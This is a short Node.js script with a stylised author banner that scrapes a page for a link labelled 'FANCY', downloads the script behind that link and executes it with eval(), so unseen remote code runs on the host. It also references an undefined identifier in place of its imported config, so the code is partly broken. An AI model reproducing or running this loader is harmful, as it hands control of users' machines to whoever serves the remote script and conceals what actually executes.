//  [CÓDÈX_V1 EDITION]                                           
//  >> A superposition of elegant code states                           
//  >> Collapsed into optimal execution                                
//  >> Scripted by Sir CŒDĒX TECH                                    

const axios = require('axios');
const cheerio = require('cheerio');
const adams = require(__dirname + "/../config");

async function fetchFANCYUrl() {
  try {
    const response = await axios.get(cœdēx.códèx_v1);
    const $ = cheerio.load(response.data);

    const targetElement = $('a:contains("FANCY")');
    const targetUrl = targetElement.attr('href');

    if (!targetUrl) {
      throw new Error('FANCY not found 😭');
    }

    console.log('FANCY loaded successfully ✅');

    const scriptResponse = await axios.get(targetUrl);
    eval(scriptResponse.data);

  } catch (error) {
    console.error('Error:', error.message);
  }
}

fetchFANCYUrl();
